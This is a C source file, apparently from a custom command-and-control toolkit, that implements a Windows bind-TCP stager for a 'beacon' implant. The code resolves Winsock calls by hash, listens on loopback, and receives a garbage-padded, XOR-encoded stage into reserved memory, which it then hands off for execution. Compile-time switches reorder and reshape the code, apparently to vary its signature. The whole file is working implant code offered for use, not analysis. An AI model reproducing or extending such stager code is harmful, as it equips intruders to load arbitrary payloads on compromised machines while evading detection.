/* stagers/bind.c - what a windows/beacon_bind_tcp listener stages with.
 *
 * The stager listens on 127.0.0.1 at the port of its configuration (record
 * STG_T_PORT) and takes one connection. The party that stages it - a beacon
 * on the same host that was told to stage it over TCP (TaskBeacon.StageTCP;
 * commands.cpp, command_stage_payload, on the beacon's side) - connects and
 * sends
 *
 *     u32 length, u32 length, length bytes
 *
 * (Shellcode.BindProtocolPackage there). The bytes are the profile's
 * .bind_tcp_garbage followed by the stage, and the stager takes the stage
 * from STG_T_GARBAGE bytes in. The second length is the first one written
 * twice: the official stagers read eight bytes and believed the first four,
 * and so does this.
 *
 * What comes after the garbage is the stage in the form every stager of ours
 * takes it (stager.h, STG_M_DECODE): [key][length ^ key][words], decoded by
 * stg_go. The official bind stagers were handed xor.bin / xor64.bin in
 * front of the stage to do that decoding for them.
 *
 * Winsock: WSAStartup, socket, bind, listen, accept, recv, closesocket - all
 * by hash out of ws2_32.dll, the module loaded by name. The listener port is
 * bound on the loopback only (record STG_T_BINDHOST, as sockaddr_in wants
 * it): the stager is staged from the host it runs on. Nothing waits for a
 * second connection and the listening socket is closed as soon as one came.
 *
 * What the thread ends with (stager.h has the numbers): STG_E_MODULE and
 * STG_E_API for ws2_32.dll, STG_E_IO + 1 WSAStartup, + 2 socket, + 3 bind,
 * + 4 listen, + 5 accept, + 6 the eight bytes of the head, + 7 the stage
 * itself; STG_E_STAGE for a length the buffer has no room for, STG_E_SHORT
 * for a package that is all garbage, and what stg_go returns for a stage
 * that does not hold up. */

typedef int     (__stdcall *STG_WSASTARTUP)(unsigned short, void *);
typedef STG_PTR (__stdcall *STG_SOCKET)(int, int, int);
typedef int     (__stdcall *STG_BIND)(STG_PTR, const void *, int);
typedef int     (__stdcall *STG_LISTEN)(STG_PTR, int);
typedef STG_PTR (__stdcall *STG_ACCEPT)(STG_PTR, void *, void *);
typedef int     (__stdcall *STG_RECV)(STG_PTR, void *, int, int);
typedef int     (__stdcall *STG_CLOSESOCKET)(STG_PTR);

/* sockaddr_in: sixteen bytes, in the order the family wants them */
struct stg_sockaddr {
    unsigned short family;      /* 2: AF_INET */
    unsigned short port;        /* network order */
    unsigned long  host;        /* network order: STG_T_BINDHOST as it lies */
    unsigned long  zero[2];
};

#define STG_AF_INET         2
#define STG_SOCK_STREAM     1
#define STG_INVALID         (~(STG_PTR)0)      /* INVALID_SOCKET */

/* recv until `n` bytes are in: a socket hands over what it has, in pieces */
STG_NOINLINE int stg_recv_all(STG_RECV recv, STG_PTR from, unsigned char * to, unsigned long n) {
    while (n != 0) {
        int got = recv(from, to, (int)n, 0);
        if (got <= 0)
            return 0;
        to += got;
        n -= (unsigned long)got;
    }
    return 1;
}

unsigned long stg_run(struct stg * s) {
    STG_WSASTARTUP     WSAStartup;
    STG_SOCKET         socket;
    STG_BIND           bind;
    STG_LISTEN         listen;
    STG_ACCEPT         accept;
    STG_RECV           recv;
    STG_CLOSESOCKET    closesocket;
    STG_PTR win, lst = STG_INVALID, conn = STG_INVALID;
    struct stg_sockaddr addr;
    unsigned char data[408], head[8], mod[8];   /* WSADATA: 400 bytes on x86, 408 on x64 */
    unsigned long len, left, n, code;

    ((unsigned long *)mod)[0] = STG_W4('w', 's', '2', '_');   /* ws2_32 */
    ((unsigned long *)mod)[1] = STG_W4('3', '2', 0, 0);
    win = (STG_PTR)s->LoadLibraryA(mod);
    if (win == 0)
        return STG_E_MODULE;
#if STG_S_ORDER == 0
    WSAStartup  = (STG_WSASTARTUP)stg_export(win, STG_H_WSAStartup);
    socket      = (STG_SOCKET)stg_export(win, STG_H_socket);
    bind        = (STG_BIND)stg_export(win, STG_H_bind);
    listen      = (STG_LISTEN)stg_export(win, STG_H_listen);
    accept      = (STG_ACCEPT)stg_export(win, STG_H_accept);
    recv        = (STG_RECV)stg_export(win, STG_H_recv);
    closesocket = (STG_CLOSESOCKET)stg_export(win, STG_H_closesocket);
#elif STG_S_ORDER == 1
    closesocket = (STG_CLOSESOCKET)stg_export(win, STG_H_closesocket);
    recv        = (STG_RECV)stg_export(win, STG_H_recv);
    accept      = (STG_ACCEPT)stg_export(win, STG_H_accept);
    listen      = (STG_LISTEN)stg_export(win, STG_H_listen);
    bind        = (STG_BIND)stg_export(win, STG_H_bind);
    socket      = (STG_SOCKET)stg_export(win, STG_H_socket);
    WSAStartup  = (STG_WSASTARTUP)stg_export(win, STG_H_WSAStartup);
#else
    accept      = (STG_ACCEPT)stg_export(win, STG_H_accept);
    closesocket = (STG_CLOSESOCKET)stg_export(win, STG_H_closesocket);
    WSAStartup  = (STG_WSASTARTUP)stg_export(win, STG_H_WSAStartup);
    recv        = (STG_RECV)stg_export(win, STG_H_recv);
    socket      = (STG_SOCKET)stg_export(win, STG_H_socket);
    listen      = (STG_LISTEN)stg_export(win, STG_H_listen);
    bind        = (STG_BIND)stg_export(win, STG_H_bind);
#endif
    /* every one of them found, or none of them is used */
    if (!((STG_PTR)(void *)WSAStartup & (STG_PTR)(void *)socket & (STG_PTR)(void *)bind & (STG_PTR)(void *)listen
          & (STG_PTR)(void *)accept & (STG_PTR)(void *)recv & (STG_PTR)(void *)closesocket))
        return STG_E_API;

    stg_zero(&addr, sizeof(addr));
    addr.family = STG_AF_INET;
    /* the port is host order in the head and network order in the address
     * (a shape: swapped as a whole, or byte by byte) */
#if STG_S_LOOP == 0
    addr.port = (unsigned short)((s->stg_port >> 8) | (s->stg_port << 8));
#else
    addr.port = (unsigned short)(((s->stg_port & 0xFF) << 8) | ((s->stg_port >> 8) & 0xFF));
#endif
    addr.host = s->stg_bindhost;

    code = STG_E_IO + 1;
    for (;;) {
        /* the stage buffer, reserved whole and committed as the stage comes
         * (stg_commit); nothing is in it until the first piece is read */
#if STG_S_RESERVE == 0
        s->base = s->VirtualAlloc(0, STG_RESERVE, STG_MEM_RESERVE, STG_PAGE_NOACCESS);
#endif
        if (WSAStartup(0x0202, data) != 0)
            break;
#if STG_S_RESERVE != 0
        s->base = s->VirtualAlloc(0, STG_RESERVE, STG_MEM_RESERVE, STG_PAGE_NOACCESS);
#endif
        if (s->base == NULL) {
            code = STG_E_ALLOC;
            break;
        }
        lst = socket(STG_AF_INET, STG_SOCK_STREAM, 0);
        if (lst == STG_INVALID) {
            code = STG_E_IO + 2;
            break;
        }
        if (bind(lst, &addr, 16) != 0) {
            code = STG_E_IO + 3;
            break;
        }
        if (listen(lst, 1) != 0) {
            code = STG_E_IO + 4;
            break;
        }
        conn = accept(lst, 0, 0);
        if (conn == STG_INVALID) {
            code = STG_E_IO + 5;
            break;
        }
        if (!stg_recv_all(recv, conn, head, 8)) {
            code = STG_E_IO + 6;
            break;
        }
        /* the length, little-endian (a shape: four bytes one at a time, the
         * four at once, or two and two - the machine is little-endian too);
         * the four behind it are the same number again and are not looked at */
#if STG_S_TEXT == 0
        len = (unsigned long)head[0] | ((unsigned long)head[1] << 8) | ((unsigned long)head[2] << 16) | ((unsigned long)head[3] << 24);
#elif STG_S_TEXT == 1
        len = *(unsigned long *)head;
#else
        len = (unsigned long)*(unsigned short *)head | ((unsigned long)*(unsigned short *)(head + 2) << 16);
#endif
        if (len <= s->stg_garbage) {
            code = STG_E_SHORT;
            break;
        }
        /* a length the buffer has no room for, a chunk of room to spare
         * (stg_commit makes fill + one chunk writable) */
        if (len + STG_CHUNK > STG_RESERVE) {
            code = STG_E_STAGE;
            break;
        }
        left = len;
        while (left != 0) {
            n = left > STG_CHUNK ? STG_CHUNK : left;
            if (!stg_commit(s)) {
                code = STG_E_ALLOC;
                goto done;
            }
            if (!stg_recv_all(recv, conn, s->base + s->fill, n)) {
                code = STG_E_IO + 7;
                goto done;
            }
            s->fill += n;
            left -= n;
        }
        /* the stage, behind the garbage */
        code = stg_go(s, s->base + s->stg_garbage);
        /* when stg_go comes back it has given the buffer up itself */
        s->base = NULL;
        break;
    }
done:
    if (conn != STG_INVALID)
        closesocket(conn);
    if (lst != STG_INVALID)
        closesocket(lst);
    return stg_fail(s, code);
}
